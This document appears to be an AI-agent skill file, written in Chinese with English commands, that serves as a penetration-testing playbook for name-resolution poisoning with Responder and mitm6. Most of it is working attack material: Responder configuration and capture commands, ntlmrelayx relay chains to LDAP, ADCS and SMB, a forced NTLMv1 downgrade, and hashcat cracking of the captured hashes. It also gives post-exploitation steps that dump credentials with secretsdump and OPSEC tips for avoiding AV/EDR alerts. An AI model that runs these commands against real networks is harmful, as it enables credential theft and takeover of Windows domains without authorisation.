---
name: name-resolution-poisoning
description: >-
  使用 Responder 和 mitm6 深入解析 LLMNR/NBT-NS/mDNS 投毒。涵盖凭据捕获流程、中继目标选择、哈希格式分析以及攻击链。
---

# 名称解析投毒 — Responder 与 mitm6 深入解析

> [network-protocol-attacks](./SKILL.md) §2–§4 的补充参考。当你需要详细的 Responder 配置、中继链或凭据格式分析时加载。

---

## 1. RESPONDER 配置

### 核心配置 — `/opt/Responder/Responder.conf`

```ini
[Responder Core]
; Turn specific servers on/off
SQL      = On
SMB      = On
RDP      = On
Kerberos = On
FTP      = On
POP      = On
SMTP     = On
IMAP     = On
HTTP     = On
HTTPS    = On
DNS      = On
LDAP     = On
DCERPC   = On
WinRM    = On

; Authentication type
; For relay: use Off for SMB and HTTP to avoid capturing (let ntlmrelayx handle it)
; For capture: keep On

[HTTP Server]
; Challenge to use for HTTP NTLM
Challenge = Random
```

### 用于捕获模式的 Responder

```bash
# Full capture — all protocols
responder -I eth0 -dwPv

# Output: /opt/Responder/logs/
# Files: HTTP-NTLMv2-CLIENT_IP.txt, SMB-NTLMv2-CLIENT_IP.txt, etc.
# Format: USER::DOMAIN:challenge:response:blob
```

### 用于中继模式的 Responder

```bash
# Disable SMB and HTTP servers in Responder.conf (let ntlmrelayx handle auth)
# Responder.conf: SMB = Off, HTTP = Off

responder -I eth0 -dwPv

# In parallel terminal:
ntlmrelayx.py -tf targets.txt -smb2support
```

---

## 2. 中继目标选择

### 识别未强制 SMB 签名的目标

```bash
# CrackMapExec — find hosts with SMB signing disabled
crackmapexec smb SUBNET/24 --gen-relay-list targets.txt
# Output: targets.txt with IPs where signing is not required

# Nmap
nmap -p 445 --script smb2-security-mode SUBNET/24
# Look for: "Message signing enabled but not required"
```

### 按协议划分的中继目标

| 中继目标 | 要求 | 命令 | 影响 |
|---|---|---|---|
| SMB | 不要求签名 | `ntlmrelayx.py -tf targets.txt` | 若为管理员则可代码执行 |
| LDAP(S) | DC 未强制签名 | `ntlmrelayx.py -t ldaps://DC` | 修改 AD 对象、RBCD |
| MSSQL | 无 EPA | `ntlmrelayx.py -t mssql://DB -q "QUERY"` | SQL 执行 |
| HTTP(S) | 接受 NTLM 认证 | `ntlmrelayx.py -t http://TARGET/endpoint` | 以受害者身份执行 Web 操作 |
| IMAP | NTLM 认证 | `ntlmrelayx.py -t imap://EXCHANGE` | 访问邮件 |
| SMTP | NTLM 认证 | `ntlmrelayx.py -t smtp://EXCHANGE` | 以受害者身份发送邮件 |

### 高价值中继链

```bash
# Chain 1: Responder → ntlmrelayx → LDAP → RBCD → silver ticket
ntlmrelayx.py -t ldaps://DC01 --delegate-access
# Creates machine account, sets RBCD → use getST.py for service ticket

# Chain 2: Responder → ntlmrelayx → LDAP → shadow credentials
ntlmrelayx.py -t ldaps://DC01 --shadow-credentials --shadow-target TARGET$

# Chain 3: Responder → ntlmrelayx → ADCS → certificate
ntlmrelayx.py -t http://CA01/certsrv/certfnsh.asp --adcs --template DomainController

# Chain 4: mitm6 → ntlmrelayx → LDAP → delegate
mitm6 -d domain.com &
ntlmrelayx.py -6 -t ldaps://DC01 -wh fakewpad.domain.com --delegate-access
```

---

## 3. 凭据格式分析

### NetNTLMv1 哈希

```
user::DOMAIN:LM_RESPONSE:NTLM_RESPONSE:SERVER_CHALLENGE
```

- Hashcat 模式：`5500`
- 如果 Responder 使用固定 challenge（`1122334455667788`）则可降级
- 使用固定 challenge → 可通过 `crack.sh` / 彩虹表瞬间破解

```bash
# Force NTLMv1 downgrade (Responder.conf):
Challenge = 1122334455667788

# Then submit to crack.sh or use rainbow tables
# NTLMv1 with ESS: extract the real NT hash via DES cracking
```

### NetNTLMv2 哈希

```
user::DOMAIN:SERVER_CHALLENGE:NTProofStr:BLOB
```

- Hashcat 模式：`5600`
- 无法使用彩虹表（包含随机的客户端 challenge）
- 需要字典 + 规则攻击

```bash
hashcat -m 5600 ntlmv2_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 5600 ntlmv2_hashes.txt rockyou.txt -r /usr/share/hashcat/rules/dive.rule
```

### 破解优先级

```
1. NTLMv1 (mode 5500) → crack first, fastest
2. NTLMv1-ESS with fixed challenge → crack.sh for free
3. NTLMv2 (mode 5600) → dictionary + rules
4. If cracking fails → relay instead of crack
```

---

## 4. mitm6 详细工作流

### 前置条件

```bash
pip install mitm6
# Requires: scapy, twisted, ldap3
```

### 攻击流程

```
Step 1: mitm6 sends DHCPv6 replies → victim gets IPv6 + attacker as DNS
Step 2: Victim DNS queries (IPv6) go to attacker
Step 3: Attacker returns WPAD config → forces NTLM auth
Step 4: ntlmrelayx captures NTLM and relays to target
```

```bash
# Terminal 1: mitm6
mitm6 -d domain.com -i eth0

# Terminal 2: ntlmrelayx with LDAP relay
ntlmrelayx.py -6 -t ldaps://DC01.domain.com -wh fakewpad.domain.com -l lootdir

# -6       : listen on IPv6
# -wh      : WPAD host to inject
# -l       : loot directory for dumped data
# --delegate-access : create machine account + set RBCD
```

### 中继成功后的后利用

```bash
# If --delegate-access succeeded:
# 1. Get service ticket via RBCD
getST.py -spn cifs/TARGET.domain.com -impersonate administrator \
    domain.com/'MACHINE$':'PASSWORD' -dc-ip DC_IP

# 2. Use ticket
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass TARGET.domain.com
```

---

## 5. 故障排查

| 问题 | 原因 | 修复 |
|---|---|---|
| 未捕获到哈希 | 通过 GPO 禁用了 LLMNR/NBT-NS | 尝试 mitm6（DHCPv6 更难禁用） |
| 只有机器账户 | 机器发起的查询多于用户 | 等待或触发用户查询（例如钓鱼链接指向 `\\attacker\share`） |
| 中继失败提示 "signing required" | 目标强制 SMB 签名 | 改为中继到 LDAP/HTTP/MSSQL |
| mitm6 无响应 | 目标上禁用了 IPv6 | 回退到 LLMNR/WPAD |
| NTLMv2 无法破解 | 强密码 | 使用中继，不要浪费时间破解 |
| Responder 冲突 | 网络中存在另一个 LLMNR 响应器 | 检查合法的 WPAD/LLMNR，先使用 `-A` 模式 |

---

## 6. OPSEC 注意事项

- 先在分析模式（`-A`）下运行 Responder 以评估流量
- 将投毒限制在特定目标以减少噪音
- 仅在需要 NTLMv1 降级时才在 Responder 中使用 `--lm` 标志
- mitm6 会影响网段内所有主机 — 使用 `-hw` 过滤目标
- 攻击后清理 DHCPv6 租约（约持续 300 秒）
- 监控 AV/EDR 是否对工具特征发出告警
